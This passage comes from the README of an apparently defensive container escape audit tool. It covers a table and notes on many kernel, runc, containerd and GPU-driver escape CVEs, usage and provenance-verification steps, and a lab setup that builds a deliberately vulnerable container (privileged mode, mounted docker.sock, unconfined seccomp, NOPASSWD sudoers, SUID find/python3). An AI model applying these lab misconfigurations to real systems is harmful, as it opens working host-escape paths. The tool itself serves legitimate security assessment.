| CVE-2026-50195 | containerd CRI Checkpoint Image Cache Poisoning | 8.8 | | |
| CVE-2026-53488 | containerd Image LABEL Host Command Execution | 8.3 | | |
| CVE-2026-53492 | containerd CDI Annotation Host-Mount Injection | 6.8 | | |
| CVE-2026-53489 | containerd Checkpoint-Restore Host File Read | VERIFY | | |
| CVE-2026-47262 | containerd Image-Triggered Runtime DoS | VERIFY | | |
| CVE-2026-23268 | CrackArmor AppArmor Confused Deputy (anchors 11-CVE set) | 7.8 | | |
| CVE-2026-46215 | DRM GEM change_handle UAF (render-node LPE / escape) | 7.8 | | |
| CVE-2026-64600 | RefluXFS — XFS reflink CoW overwrite (LPE / escape) | VERIFY | | |
| CVE-2026-53264 | net/sched act_api use-after-free (tc-action LPE) | 7.8 | | |
| CVE-2026-72137 | xfrm nat_keepalive double-free (LPE) | 7.8* | | |
| CVE-2026-80521 | AF_UNIX SCC garbage-collector UAF — unprivileged container escape to host root (public exploit; Ubuntu unpatched) | 7.8 | | |
| CVE-2026-52910 | reuseport cBPF RCU UAF — container-escape PoC (DepthFirst) | 7.8* | | |
| CVE-2026-64564 | SCTPhantom (SCTP ASCONF transport UAF; container-to-host, no CAP) | 8.5 | | |
| CVE-2026-43501 | Route of Root (IPv6 RPL SRH corruption; LPE + container escape via core_pattern; kernelCTF PoC) | VERIFY | | |
| CVE-2025-39964 | AF_ALG concurrent-write race UAF (container escape to host root; kernelCTF PoC; distinct from Copy Fail) | 7.3* | | |
| CVE-2026-98432 | IPv4 TCP inet_opt/ireq_opt UAF — remote unauthenticated root RCE (node posture, not a from-container escape) | 9.8 | | |
| CVE-2026-99999 | PwnEscape (IPv4 csum_start validation; KVM guest→host escape; unreproduced local container path via userns + tun/AF_PACKET) | 9.3† | | |
| CVE-2026-98260 | Infinity Core: POSIX CPU timers UAF (exec/de_thread race); LPE + container escape; public PoC | 7.8† | | |
| CVE-2026-98256 | Infinity Core: sigqueue UAF (exec/PID-swap race); LPE + container escape; public PoC | 7.8† | | |
| CVE-2026-89754 | Infinity Core: mm pagewalk OOB write (mincore/madvise) overwrites struct cred; LPE + container escape; public PoC | 7.8† | | |
| CVE-2026-80775 | Infinity Core: futex hash UAF (shared mm, nested vfork); page-cache passwd overwrite; LPE + container escape; public PoC | VERIFY† | | |
| CVE-2026-98385 | Infinity Core: scheduler-cache UAF (freed mm_struct; CONFIG_SCHED_CACHE + multi-LLC); LPE + container escape; public PoC | 7.8† | | |
| CVE-2026-97941 | Infinity Core: SLUB partial-list ABA corruption; DoS-only (kernel panic), no privesc chain | LOW† | | |
| CVE-2026-47591 | NvRoot (NVIDIA GPU driver page-cache write; container escape to host root from a GPU container) | 7.8‡ | | |
| CVE-2026-47501 | ForgePtr (NVIDIA GPU driver event-buffer UAF; container escape to host root from a GPU container) | 7.8‡ | | |
| CVE-2026-65152 | NVIDIA kernel-mode driver incorrect-authorization (host-shared read-only memory write; container escape; higher fix points than NvRoot/ForgePtr) | 8.8‡ | | |
| CVE-2026-47597 | NVIDIA open GPU kmod UAF (GPU container → host root; shares NvRoot fix versions; R575 unfixed) | 7.8‡ | | |
| CVE-2026-47595 | Bad UVM (NVIDIA GPU driver read-only-memory write via UVM permissions; container escape) | 7.5‡ | | |
| CVE-2026-119101 | runc CRIU restore external-mount symlink → host path bind-mounted read-write (container isolation break) | 7.9§ | | |
| CVE-2026-99567 | assoc_array keyring tree-corruption LPE (overwrites effective capabilities → local root; public PoC ~88%) | 7.8 | | |
| CVE-2026-95839 | containerd malformed-digest image-pull DoS (kubelet retry loop disrupts the worker node; not an escape) | 7.1§ | | |
| CVE-2026-64561 | Zapscape (KVM/x86 shadow-MMU stale-root UAF; guest→host + /dev/kvm LPE) | 7.0 | | |
| CVE-2025-31133 | runc maskedPaths /dev/null symlink container escape | 7.3 | | |
| CVE-2025-52565 | runc /dev/console bind-mount race container escape | 7.3 | | |
| CVE-2025-52881 | runc /proc write-redirect (LSM-bypass) container escape | 7.3 | | |
| CVE-2025-37947 | ksmbd streams_xattr out-of-bounds write LPE (public PoC) | 5.5 | | |
| CVE-2024-0582 | io_uring PBUF page-reuse UAF (LPE; public Exodus exploit) | 7.8 | | |
| CVE-2025-40364 | io_uring provided-buffer ring-state flaw (vendor-rated DoS) | 3.3* | | |
| CVE-2025-21863 | io_uring opcode Spectre-v1 speculation hardening gap (info-leak) | 4.7* | | |

> Table CVSS marked `*` is a disputed/vendor-corrected score (see the notes); `†` marks a score or identifier carrying a `VERIFY` caveat explained below; `‡` marks an NVIDIA **driver-version** component CVE (not a kernel-version entry) — these are `check_type=manual` and are version-verdicted by the script's check 70, not the kernel-version CVE engine. The six Infinity Core entries (Hyunwoo Kim / V4bel, Oct 2026; public PoCs) carry `†` because their CVSS is disputed/pending (sources split 7.0/6.3/7.8, NVD pending) — encoded at HIGH, except CVE-2026-97941 which is DoS-only and scored LOW. The NVIDIA driver bugs are NVIDIA-rated 7.5–8.8; fixed builds are per-branch — see NVIDIA's 2026-09-30 and 2026-12-07 bulletins. `§` marks a **runtime-component** CVE (runc / containerd) — `check_type=manual`, compared against the runtime version (the script's runtime probe), not the kernel. **In-the-wild note:** the NVIDIA GPU-driver escape *class* is exploited in the wild (the Dec 2026 NHN Cloud breach escaped GPU containers into hypervisors), but the specific CVE used was not published, so the individual NVIDIA rows keep a blank ITW column while their database notes record the class as known-exploited.

> **CVE-2026-98432 (IPv4 TCP inet_opt/ireq_opt UAF) — remote root, node posture.** A use-after-free race in the IPv4 TCP stack: IP options attached to an incoming connection (`inet_opt` / `ireq_opt`) are freed with a plain `kfree()` in two destructors while another CPU can still read them. A crafted connection — a SYN carrying IPv4 options to a listening IPv4 TCP port, then a retransmission — races the free against a concurrent read, giving **remote, unauthenticated** kernel memory corruption and (per the reported exploit) code execution as root. CVSS **9.8**. **Scope:** this is deliberately *not* framed as a container escape — it is a remote network attack on the node's kernel, tracked as **node posture**, because an unpatched node with a reachable IPv4 TCP listener is remotely rootable and that collapses all container isolation on it. Not MPTCP-specific (MPTCP was only the vector in the demonstrated exploit); a related path exists when `net.ipv4.tcp_migrate_req=1`. Introduced 4.4; fixed commit `e3f33b0a1d89` ("ipv4: free inet_opt and ireq_opt after an RCU grace period"), mainline 7.3 and stable 5.10.272 / 5.15.223 / 6.1.190 / 6.6.159 / 6.12.113 / 6.18.56 / 7.2.10. `kernel_version` check; distro kernels defer to the vendor tracker. No public exploit — a working root exploit was reported by Anthropic (2026-10-27) but not released; `itw=no`, not CISA KEV. Mitigations are network-/config-side (firewall inbound IP-options packets, keep `tcp_migrate_req=0`, minimise exposed listeners).

> **CVE-2026-99999 (PwnEscape) — VM escape, tracked for its container edge.** A validation flaw in the Linux **host** kernel's IPv4 output path (`virtio_net_hdr_to_skb` → `ip_do_fragment` / `skb_checksum_help`) — **not** in KVM/the hypervisor. A guest-supplied `virtio_net_hdr` with a malicious `csum_start`/`csum_offset` is accepted and later honoured, causing the host to write a checksum out of bounds, rewrite the IPv4 IHL and disclose/overwrite kernel heap. CVSS **9.3** (`S:C`). Primarily a **KVM/Firecracker guest→host escape**; it is in the database because the host-kernel bug has a documented — but **unreproduced** — **local container path** via an unprivileged user namespace + a `tun`/`AF_PACKET` device, which the disclosure flags for shared CI runners running rootless containers (the same rationale by which Zapscape/Januscape are tracked). Treat container reachability as plausible-but-unconfirmed. ~18-year-old bug (introduced 2.6.27, commit `f43798c27684`); fixed commit `6785011f8b16`, mainline 7.3 and stable 5.10.272 / 5.15.223 / 6.1.190 / 6.6.159 / 6.12.113 / 6.18.57 / 7.2.11. `kernel_version` check; distro kernels defer to the vendor tracker. AI-discovered ("Pwn AI"); `itw=no`, no full public exploit chain (a primitive repro exists). **The `†` on its table CVSS:** the `CVE-2026-99999` identifier is the one in universal public circulation but looks like a placeholder — the entry carries a `[VERIFY CVE ID]` note pending a possible canonical reassignment.

> **2026-07-20 sweep (containerd CRI cluster + CrackArmor).** The 2026-06 containerd CRI-plugin cluster — CVE-2026-50195 (cross-pod RCE via checkpoint image-cache poisoning), CVE-2026-53488 (image LABEL host command exec), CVE-2026-53492 (CDI annotation host-mount injection), CVE-2026-53489 (checkpoint-restore host file read), CVE-2026-47262 (image DoS) — is `component=containerd` and fixed in containerd 2.3.2 / 2.2.5 / 2.1.9 / 2.0.10 / 1.7.33; check 52 now computes a branch-aware verdict and the `manual` dispatch renders a definitive finding when a containerd binary is reachable. CrackArmor (CVE-2026-23268 anchoring the eleven-CVE Qualys AppArmor set) is a `kernel_version` entry with `introduced=4.11` and `vendor_defer` to the distro trackers, since the fixes are distro-backported. `VERIFY` markers: CVE-2026-53489 and CVE-2026-47262 CVSS, the exact containerd 1.7.x lower bound, and CrackArmor's per-CVE NVD CVSS / per-distro fixed kernel versions — confirm against the vendor advisory before relying on them for automated severity scoring. The Leaky Vessels BuildKit siblings (CVE-2024-23651/23652/23653) remain intentionally out of scope as image-build tooling; the Project Glasswing / Mythos Linux LPE is not yet encodable (still under disclosure embargo — no public CVE ID or fix commit).

> **2026-07 sweep (CVE-2026-53359, -46113, -53362, -46242, -43499).** None are CISA KEV-listed or confirmed exploited in the wild as of this pass. Several fields carry `VERIFY` markers (CVSS, some `fixed_versions`, the CVE-2026-53362 ↔ pre-CVE "ipv6_frag_escape" identity correlation) where NVD had not published a CPE configuration at the time of writing — confirm against the vendor tracker before relying on them for automated severity scoring. Januscape (CVE-2026-53359) requires its companion fix, CVE-2026-46113, to be applied at the same time — the two patch separate use-after-frees disclosed months apart in the same shared Intel/AMD shadow-MMU code path, and patching only one leaves the host exploitable. Januscape is **x86_64-only** (`arch=x86_64`) — arm64 KVM has its own, unrelated bug (ITScape, CVE-2026-46316). GhostLock introduced a regression bug in its first upstream fix attempt, tracked separately as CVE-2026-53166 — confirm the *final* fix is present, not just any patch labelled as fixing GhostLock.

> **Kernel CVEs** use the `kernel_version` or `compound` check types and are judged by the NVD-backed version engine (vulnerable / not-affected / defer / unknown). **Runtime / userspace CVEs** (CVE-2026-41326 Kata, CVE-2026-46680 containerd, CVE-2026-55686 Podman, CVE-2026-41579 / CVE-2019-5736 / CVE-2024-21626 runc, CVE-2022-0492 cgroup) use `check_type=manual` — they do not reduce to a kernel version or module test, so the engine emits a tracking finding with the component fix recorded in `component_fixed`, while live detection is done by a dedicated script check (e.g. check 52's runtime-version probe for runc). CVE-2022-0492 (cgroup) is a dual-nature entry: it is `manual` (its exploitability depends on the behavioural cgroup-v1 / CAP_SYS_ADMIN check) but also carries NVD `upstream_ranges` that the engine surfaces as a supporting version signal. For the historical runc escapes (CVE-2019-5736, CVE-2024-21626), the `manual` dispatch now consults check 52's cached runc-version result directly: if a runc binary was reachable anywhere in the run, these entries render a **definitive** verdict (confirmed vulnerable or confirmed patched) instead of the generic advisory; only when no runc binary was reachable does it fall back to the original *unknown-rather-than-safe* three-state advisory. The 2026-06 containerd CRI cluster (CVE-2026-50195 / -53488 / -53492 / -53489 / -47262) uses the same mechanism against check 52's containerd probe, with a **branch-aware** compare (`CONTAINERD_CRI_VERDICT`) that picks the fix for the binary's own `major.minor` line (1.7→1.7.33 … 2.3→2.3.2); a branch outside the 1.7–2.3 table is left unknown/verify, never cleared. CVE-2026-46680 (containerd runAsNonRoot) is deliberately excluded from that cross-reference and keeps its own behavioural handling.

> **DirtyFrag family.** CVE-2026-43503 (DirtyClone), CVE-2026-46300 (Fragnesia), and CVE-2026-43284 / CVE-2026-43500 (Dirty Frag) are sibling page-cache-write LPEs sharing one primitive: file-backed page-cache memory treated as a writable network buffer because the `SKBFL_SHARED_FRAG` marker is dropped along some skb path. **Important:** CVE-2026-46300 and CVE-2026-43503 are a single upstream remediation split across two CVE IDs — the kernel CNA assigned 43503 to the *second* Fragnesia commit (`48f6a5356a33`), and both ship together in the same vendor advisories (e.g. Debian DSA-6295-1). Track and patch them as a pair; a host fixed for one but not the other is not protected. The esp4/esp6/rxrpc module audit (check 46) and the kernel-version test together gate this family.

> **CVE-2026-72137 (xfrm nat_keepalive double-free).** A double-free in `nat_keepalive_send()`: the IPsec NAT-keepalive skb is freed on an IPv4/IPv6 send-helper error, but once `ip_build_and_send_pkt()` / `ip6_xmit()` has taken ownership the stack may already have freed it. A controllable heap-corruption primitive → local privilege escalation; a public exploit (NebuSec) targets Ubuntu 26.04. Reaching it needs the ability to configure an xfrm/IPsec state with NAT-T keepalive and induce a send error — `CAP_NET_ADMIN`, held directly or obtained via an unprivileged user+net namespace — so it is the same container-reachability class as the net/sched act_api UAF (CVE-2026-53264), covered by the capability/namespace checks (check 44). **CVSS caveat (the `*` in the table):** the only published score is a *secondary* CVSS 3.1 of 9.8 with an `AV:N/PR:N` (remote, unauthenticated) vector — that is an automated mis-score, since the vulnerable free is on the *local transmit* path, not attacker-supplied inbound packets. The database uses a practical-impact **7.8** (local LPE, `AV:L/PR:L`) with the rationale recorded in the entry's `cvss` field, marked `VERIFY` pending an NVD primary score (NVD status "Received"). Encoded `kernel_version` with `introduced=6.10` (the nat_keepalive feature's origin) and `fixed_versions=none` + `vendor_defer` — the four stable backport commits (`226f4a490d1a` / `5b0c4c916f20` / `a8a7e6a9ff8a` / `d0a4dc7efa82`) are recorded but clean stable version strings were not published at authoring; confirm against the vendor tracker.

> **2024/2025 backfill (runc trio, ksmbd, io_uring).** The **runc trio** (CVE-2025-31133 / -52565 / -52881, Nov 2025) are `component=runc` entries — the CVE engine records the fix (runc 1.2.8 / 1.3.3 / 1.4.0-rc.3) and defers the live verdict to check 52 (runc version) and check 26 (masked-path probe), the same pattern as CVE-2019-5736 / CVE-2024-21626. **CVE-2025-37947** (ksmbd `streams_xattr` OOB write) is `compound`, module-gated on `ksmbd`; it has a public working LPE exploit (Doyensec, Ubuntu 22.04.5), vendor CVSS 5.5. **CVE-2024-0582** is the 2024 backdate — a genuine HIGH io_uring page-reuse UAF (Jann Horn / Project Zero) with a public weaponised exploit (Exodus), clean `[verified]` versions (introduced 6.4, fixed 6.6.5). The two `*`-marked io_uring rows are scored below their NVD auto-values on purpose: **CVE-2025-40364** is vendor-rated a DoS (Amazon 3.3, availability-only) and **CVE-2025-21863** is a Spectre-v1 opcode-speculation hardening gap (side-channel info-leak, Amazon 4.7), not memory-corruption LPEs — both are retained at honest LOW under a "flag it if the vulnerable code is present" posture rather than dropped, so the database stays comprehensive without letting sub-threshold bugs sit at the same severity as real escapes. **Not included:** CVE-2025-21333, which is a *Microsoft Windows Hyper-V* CVE and cannot apply to a Linux host.

> **DepthFirst container escapes (2026-09).** **CVE-2026-80521** (AF_UNIX SCC garbage-collector UAF) is the standout — an *unprivileged process in a default container* escapes to *host root* via a public exploit, and it is reachable through ordinary AF_UNIX/SCM_RIGHTS operations that seccomp and namespaces do not block, so it is version-gated with universal reachability (no module/socket gate) and defers to the vendor tracker for distro kernels (Ubuntu 22.04/24.04/26.04 were unpatched at disclosure). Introduced 6.10 (backported to 6.1/6.6), fixed 7.1.10/7.2. **CVE-2026-52910** (reuseport cBPF RCU UAF) is its sibling PoC from the same disclosure; its CVSS is disputed (7.8 vs 6.4, hence the `*`) and it carries `[VERIFY]` markers on exact versions pending NVD transcription. Both are retained as genuine escape primitives with public PoCs; neither is on CISA KEV.

> All version-dependent kernel CVEs now carry NVD-verified `upstream_ranges` (and `distro_status` where Debian/Ubuntu package versions are confirmed). The remaining items needing confirmation before a "patched" verdict is relied upon are: **CVE-2026-46316** (ITScape — no NVD entry published yet; encoded with its introduced floor only, so 6.9+ arm64 kernels are treated as not-vulnerable pending fixed-version data), the `component_fixed` for **CVE-2026-55686** (Podman — awaiting the version from GHSA-q6r4-3wmg-fwcq), and some exact Ubuntu `ABI.upload` package builds and Debian package strings marked `[approx]` in the conf. Confirm these against your distribution's security tracker. Note CVE-2026-46333's CVSS is disputed (NVD 5.5 vs Red Hat/Qualys "Important"); the database uses 7.8 for practical-impact alerting. ITScape (CVE-2026-46316) is **arm64-only**; its `arch=arm64` key means the engine reports it as N/A on non-arm64 hosts (see [Architecture-specific CVEs](#architecture-specific-cves)), and check 51 provides an architecture-aware behavioural probe.

## Usage

The recommended way to obtain the tool is from a **verified GitHub release**, so you can confirm provenance before running anything with elevated privileges. A direct `curl` from `main` is also available for quick, throwaway lab use.

### Option A — verified release (recommended)

Requires the [GitHub CLI](https://cli.github.com/) (`gh`) and [`slsa-verifier`](#verifying-the-download).

```bash
# Download the released artifacts and their signed provenance
gh release download --repo liamromanis101/K8s-container_escape_audit \
  --pattern "container_escape_audit.sh" \
  --pattern "cve_checks.conf" \
  --pattern "multiple.intoto.jsonl"

# Verify provenance (both files at once) before trusting them
slsa-verifier verify-artifact container_escape_audit.sh cve_checks.conf \
  --provenance-path multiple.intoto.jsonl \
  --source-uri github.com/liamromanis101/K8s-container_escape_audit

chmod +x container_escape_audit.sh
./container_escape_audit.sh
```

A `PASSED: Verified SLSA provenance` line confirms the files are authentic before you run them.

### Option B — direct download from `main` (quick lab use)

```bash
curl -O https://raw.githubusercontent.com/liamromanis101/K8s-container_escape_audit/main/container_escape_audit.sh
curl -O https://raw.githubusercontent.com/liamromanis101/K8s-container_escape_audit/main/cve_checks.conf
chmod +x container_escape_audit.sh
./container_escape_audit.sh
```

> This route is convenient for disposable lab containers but provides **no provenance guarantee** — the files are not verified against a signed attestation. Prefer Option A for any real assessment.

Both files must be in the same directory. The script looks for `cve_checks.conf` alongside itself by default.

### Verifying the download

Releases are published with SLSA Build Level 3 provenance: a signed in-toto attestation (`multiple.intoto.jsonl`) generated by the release workflow using GitHub's OIDC identity and Sigstore keyless signing. Verifying it confirms three things at once — the files came from this repository, they were produced by the expected workflow, and their contents match the recorded digests (no tampering in transit or at rest).

Install `slsa-verifier` (current version v2.7.1) using whichever method suits you:

```bash
# Go (binary lands in $(go env GOPATH)/bin — ensure that's on your PATH)
go install github.com/slsa-framework/slsa-verifier/v2/cli/slsa-verifier@v2.7.1

# macOS (Homebrew, community-maintained formula)
brew install slsa-verifier
```

You can also download a prebuilt binary from the [slsa-verifier releases](https://github.com/slsa-framework/slsa-verifier/releases) and check it against the published `SHA256SUM.md`.

Then verify (optionally pin the expected tag with `--source-tag`):

```bash
slsa-verifier verify-artifact container_escape_audit.sh cve_checks.conf \
  --provenance-path multiple.intoto.jsonl \
  --source-uri github.com/liamromanis101/K8s-container_escape_audit \
  --source-tag v4.5
```

The provenance file is named `multiple.intoto.jsonl` because each release attests to more than one artifact. Always verify the files **as downloaded from the release** — the verifier compares the exact bytes you pass against the signed digests, so a locally modified copy will (correctly) fail.

### Options

```
--report <file>    Write detailed report to <file> exactly as given (no
                   timestamp appended)
                   Default: container_escape_report_<timestamp>.txt
--report-name <n>  Use <n> as the report file's base name, with the same
                   "_<timestamp>.txt" suffix the default uses (e.g.
                   --report-name prod-node-07 -> prod-node-07_20260714_153000.txt).
                   Ignored (with a warning) if --report is also given, since
                   --report already specifies a complete filename.
--json             Emit JSON summary to stdout
--quiet            Suppress info lines, print only WARN/CRITICAL to terminal
--no-report        Skip writing the report file
--cve-conf <file>  Path to CVE database file
                   Default: cve_checks.conf in the same directory as the script
--network          Opt-in ACTIVE probing (check 61) for UNAUTHENTICATED network
                   services reachable from this Pod: Redis, etcd, Memcached,
                   Docker Engine API, Elasticsearch, MongoDB. Connect-and-identify
                   ONLY — sends one read-only command (INFO / version / GET
                   /version) and closes; no writes, no CONFIG changes, no auth
                   brute-forcing, no exploitation. Off unless this flag is given.
                   Scoped to 127.0.0.1, the node/default-gateway IP, and the
                   Kubernetes service endpoints injected into this Pod's own
                   environment — it does NOT sweep arbitrary networks. Because it
                   makes outbound connections, only use it when the targets are
                   within your engagement scope.
--check-updates    Check the GitHub repo for a newer script release and a
                   newer CVE database, print the result, and EXIT — this is
                   a standalone mode; it does not also run the full audit.
                   Completely opt-in — no network call is made unless this
                   flag is given. Prints:
                     ## Update Check:
                     [Script]: Yes|No
                     [CVEs]: Yes|No
                   If GitHub can't be reached, prints that plainly and tells
                   you to check the repo manually. Combined with --json,
                   currently produces no output (see "Checking for updates"
                   below). See that section for exactly what it compares.
--dump-state       Print the internal system-state registry (MAC/userns/proc-sys
                   signals) after the run — useful for debugging CVE verdicts
```

### Examples

```bash
# Standard run
./container_escape_audit.sh

# Custom report path (used exactly as given, no timestamp added)
./container_escape_audit.sh --report /tmp/audit_$(hostname).txt

# Custom report NAME (timestamp still appended automatically)
./container_escape_audit.sh --report-name "$(hostname)"
# -> e.g. prod-node-07_20260714_153000.txt

# Check whether a newer script version or CVE database is available
./container_escape_audit.sh --check-updates --no-report

# JSON output, filter CRITICAL findings
./container_escape_audit.sh --json --no-report | jq '.findings[] | select(.severity=="CRITICAL")'

# Quiet terminal output with report
./container_escape_audit.sh --quiet --report ./report.txt

# Use a centralised or updated CVE database
./container_escape_audit.sh --cve-conf /etc/audit/cve_checks.conf
```

### Checking for updates

`--check-updates` compares two things independently, since the script and the CVE database can each be updated on their own schedule:

| What | Compared against | How |
|---|---|---|
| Script version | `release.txt` in the repo root (just a bare version string, e.g. `4.7`) | Semantic-version comparison against this script's own `SCRIPT_VERSION` constant |
| CVE database | `cve_release.txt` in the repo root (just a bare date, e.g. `2026-07-20`) | Date comparison against the **local** `cve_checks.conf`'s own `# Last updated: YYYY-MM-DD` trailer line — so it reflects whichever conf file you're actually running with, not an assumption baked into the script |

No network call of any kind is made unless `--check-updates` is explicitly passed — this tool otherwise makes none. If GitHub can't be reached (no network, blocked egress, or the files are temporarily unavailable), it prints that plainly and tells you to check the repository manually rather than guessing or failing silently. A result of `Unknown` for either line means the corresponding remote file was missing or unreadable, not that you're up to date — treat it the same as "couldn't check."

**Maintainers:** `release.txt` and `cve_release.txt` need to be kept current as part of the release process — see [Releasing (maintainers)](#releasing-maintainers).

### Running inside a Kubernetes pod

```bash
kubectl cp container_escape_audit.sh <namespace>/<pod>:/tmp/audit.sh
kubectl exec -n <namespace> <pod> -- bash /tmp/audit.sh --report /tmp/report.txt
kubectl cp <namespace>/<pod>:/tmp/report.txt ./audit_report.txt
```

### Running as a Kubernetes Job

```yaml
apiVersion: batch/v1
kind: Job
metadata:
  name: container-escape-audit
spec:
  template:
    spec:
      restartPolicy: Never
      containers:
        - name: audit
          image: alpine:latest
          command:
            - sh
            - -c
            - |
              apk add --no-cache bash curl && \
              curl -sO https://raw.githubusercontent.com/liamromanis101/K8s-container_escape_audit/main/container_escape_audit.sh && \
              curl -sO https://raw.githubusercontent.com/liamromanis101/K8s-container_escape_audit/main/cve_checks.conf && \
              chmod +x container_escape_audit.sh && \
              ./container_escape_audit.sh --json
```

```bash
kubectl apply -f audit-job.yaml
kubectl wait --for=condition=complete job/container-escape-audit --timeout=120s
kubectl logs job/container-escape-audit
kubectl delete job container-escape-audit
```

By default the job runs with whatever the cluster's default security context is. That's intentional -- the audit reflects the real permissions available to a workload. If you want to test a specific security context, add the relevant `securityContext` or `serviceAccountName` fields before applying.

## Lab setup for testing

This sets up a deliberately misconfigured Docker container that exercises most of the checks. Use an isolated VM only -- not on a production host or anything with sensitive data on it.

### Prerequisites

```bash
# Add yourself to the docker group
sudo usermod -aG docker $USER
newgrp docker

# Or just prefix docker commands with sudo throughout
```

### Step 1 -- start the vulnerable container

```bash
sudo docker run -d \
  --name cea_vulnerable \
  --hostname cea-target \
  --privileged \
  --pid=host \
  --ipc=host \
  --dns=8.8.8.8 \
  --dns=8.8.4.4 \
  --security-opt apparmor=unconfined \
  --security-opt seccomp=unconfined \
  --cap-add SYS_ADMIN \
  --cap-add SYS_PTRACE \
  --cap-add BPF \
  -v /var/run/docker.sock:/var/run/docker.sock \
  -v /sys:/sys:rw \
  -v $(pwd):/audit:ro \
  -e DATABASE_PASSWORD=supersecret \
  -e AWS_SECRET_ACCESS_KEY=AKIAIOSFODNN7EXAMPLEfakekey \
  -e GITHUB_TOKEN=ghp_fakeTokenForTesting \
  -e API_KEY=fake-api-key-12345 \
  ubuntu:22.04 \
  tail -f /dev/null
```

The `--dns` flags are needed because `--pid=host` combined with `--privileged` can break DNS resolution on some systems.

### Step 2 -- verify internet access

```bash
sudo docker exec -it cea_vulnerable bash
```

Once inside:

```bash
ping -c1 archive.ubuntu.com
# If that fails: echo "nameserver 8.8.8.8" > /etc/resolv.conf
```

### Step 3 -- install packages

```bash
apt-get update -qq && apt-get install -y \
  curl python3 sudo procps \
  libcap2-bin cron vim util-linux
```

### Step 4 -- configure the misconfigurations

```bash
useradd -m -s /bin/bash testuser
echo 'testuser:password' | chpasswd
echo 'ALL ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers
echo '* * * * * root echo vuln > /tmp/cron_test' > /etc/cron.d/testlab
service cron start
chmod u+s /usr/bin/find
chmod u+s /usr/bin/python3
```

### Step 5 -- run the audit

```bash
bash /audit/container_escape_audit.sh
```

Save a report and pull it to the host:

```bash
# Inside the container
bash /audit/container_escape_audit.sh --report /tmp/audit_report.txt

# From a second terminal on the host
sudo docker cp cea_vulnerable:/tmp/audit_report.txt ./audit_report.txt
```

### Step 6 -- tear down

```bash
sudo docker rm -f cea_vulnerable
```

### What to expect

| Check | Expected result | Notes |
|---|---|---|
| 1 -- Privileged | CRITICAL | --privileged flag |
| 2 -- Capabilities | HIGH x4+ | SYS_ADMIN, SYS_PTRACE, BPF etc. |
| 3 -- Namespaces | HIGH x2 | --pid=host, --ipc=host |
| 4 -- Mounts | CRITICAL | docker.sock, /sys |
| 5 -- /proc | CRITICAL | core_pattern writable via privileged |
| 7 -- Env secrets | MEDIUM x4 | DATABASE_PASSWORD, AWS key etc. |
| 8 -- Cron | HIGH | /etc/cron.d/testlab writable |
| 9 -- Auth files | CRITICAL | /etc/sudoers modified |
| 11 -- Seccomp | MEDIUM x2 | Both unconfined |
| 12 -- cgroup | CRITICAL | release_agent writable |
| 13 -- SUID | MEDIUM | find, python3 |
| 24 -- Copy Fail | CRITICAL or INFO | Depends on host kernel patch status |
| 27 -- UID mapping | HIGH | Running as root, no userns remap |
| 28 -- eBPF | CRITICAL | CAP_BPF + seccomp unconfined |
| 29 -- debugfs | MEDIUM | /sys mounted |
| 31 -- Runtime socket | CRITICAL | docker.sock mounted |
| 34 -- splice/pipe2 | HIGH | seccomp unconfined |
| 35 -- /proc PIDs | MEDIUM | --pid=host |

Checks that won't fire here (require real infrastructure): Check 15 (cloud IMDS), Check 16 (Kubelet API), Check 25 (real NVIDIA CTK), Check 30 (live Kubernetes API).

## Output

### Terminal

```
========================================================
  container_escape_audit.sh v4.5
  Container escape vector detection
  FOR AUTHORISED SECURITY ASSESSMENTS ONLY
========================================================

--- 1. Privileged container ---
[CRIT]  Container appears PRIVILEGED (CapEff=000001ffffffffff)

--- 4. Dangerous filesystem mounts ---
[CRIT]  Container runtime socket accessible: /var/run/docker.sock

--- 24. Copy Fail (CVE-2026-31431) ---
[CRIT]  VULNERABLE to Copy Fail -- AEAD socket bindable, kernel 6.5.0-21-generic

==================== SUMMARY ====================
  [CRITICAL] Container is running in privileged mode
  [CRITICAL] Container runtime socket accessible: /var/run/docker.sock
  [CRITICAL] Copy Fail (CVE-2026-31431) AF_ALG exposure
  [HIGH    ] Kubernetes service account token is readable
  [MEDIUM  ] Seccomp is disabled for this container

  CRITICAL: 3  |  HIGH: 4  |  MEDIUM: 5  |  INFO: 2
```

### JSON

```json
{
  "tool": "container_escape_audit",
  "version": "4.3",
  "timestamp": "2026-05-01T10:32:00Z",
  "host": "cea-target",
  "kernel": "6.5.0-21-generic",
  "findings": [
    {
      "id": "cve_2026_31431_copy_fail",
      "severity": "CRITICAL",
      "title": "Copy Fail (CVE-2026-31431) AF_ALG exposure",
      "what": "AF_ALG socket family is accessible and the authencesn AEAD algorithm can be bound...",
      "impact": "Allows controlled 4-byte writes into the page cache of any readable executable...",
      "exploitability": "Trivial. A single Python script achieves root reliably...",
      "recommendation": "Apply kernel patches from your distribution immediately..."
    }
  ]
}
```

## Requirements

| Tool | Required | Used for |
|---|---|---|
| `bash` | Yes | Script execution |
| `grep`, `awk`, `find`, `cat` | Yes | Core checks |
| `python3` | Optional | Copy Fail (24), eBPF (28), splice (34), io_uring (48), kTLS ULP (49) |
| `curl` | Optional | IMDS and kubelet API checks |
| `kubectl` | Optional | Kubernetes RBAC enumeration |
| `capsh` | Optional | Human-readable capability decoding |
| `ip` | Optional | Node IP detection for kubelet checks |
| `keyctl` | Optional | Kernel keyring enumeration (32) |
| `sestatus` | Optional | SELinux status |

For verifying releases (Option A): `gh` (GitHub CLI) and `slsa-verifier`. Both are optional and only needed if you verify provenance, which is recommended for real assessments.

## Severity levels

| Level | Meaning |
|---|---|
| CRITICAL | Immediate host escape likely with minimal effort |
| HIGH | Significant risk, exploitable with moderate effort or in combination with other findings |
| MEDIUM | Defence-in-depth gap, increases exploitability of other findings |
| INFO | Recorded for context and cross-referencing |

A single CRITICAL finding is generally enough for a complete host compromise. Multiple findings in combination can elevate lower-severity issues -- a MEDIUM seccomp finding combined with a HIGH capability finding can together constitute a practical escape path.

**`[MITIGATED]` console tag.** For `check_type=compound` CVEs, when the kernel is affected but a real control was actually found and confirmed in place (specifically: the vulnerable module is confirmed blacklisted in `/etc/modprobe.d`), the terminal tag reads `[MITIGATED]` instead of the plain severity word — but rendered in *that downgraded severity's own colour* (e.g. yellow for a CRITICAL-ceiling CVE downgraded to HIGH), not a separate colour, so its urgency at a glance still matches its actual risk level. This is deliberately narrower than "severity is lower than the CVE's default" — a related state (module simply not yet loaded, but *not* blacklisted, so it could auto-load at any time) also computes below the CVE's ceiling but is **not** labelled `MITIGATED`, since no protective control was actually found there; it still shows the plain severity word. This distinction exists specifically so `MITIGATED` never overstates protection that isn't really there. Note this is a console-display label only — the structured severity value used in JSON output, `--fail-on`-style thresholds, and severity counts is always the plain CRITICAL/HIGH/MEDIUM value, 